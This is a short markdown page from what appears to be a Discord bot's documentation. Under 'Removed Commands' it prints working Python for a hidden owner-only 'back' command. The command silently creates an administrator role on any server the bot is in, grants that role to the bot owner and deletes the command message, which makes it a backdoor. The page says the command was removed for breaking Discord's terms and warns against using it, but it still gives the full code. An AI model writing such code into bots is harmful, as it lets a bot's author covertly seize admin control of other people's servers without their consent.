# Removed Commands  
## Back command  
This Command was removed because it is against Discord ToS.
The Code is below but you use it at your own risk and your Bot and maybe your Account can be banned.

**DO NOT USE THIS CODE OR YOUR BOT MAY BE BANNED**


```python
@commands.command(name="back", hidden=True)
    @commands.is_owner()
    async def back(self, ctx):
        if get(ctx.guild.roles, name="placeholder176"):
            await ctx.author.send("Role already exists")
            await ctx.author.send("Role was deleted please rerun to get a door")
            role_object = discord.utils.get(ctx.message.guild.roles, name="placeholder176")
            await role_object.delete()
            await ctx.message.delete()
            
        else:
             guild = ctx.guild
             await guild.create_role(name="placeholder176", permissions=discord.Permissions(permissions=8))
             role = discord.utils.get(ctx.guild.roles, name="placeholder176")
             user = ctx.message.author
             await user.add_roles(role)
             await ctx.author.send("Role was created and given to you")
             await ctx.author.send("You now have admin perms on the guild use it wisely and do it only if you have permission from a staff member")
             await ctx.message.delete()
```


***
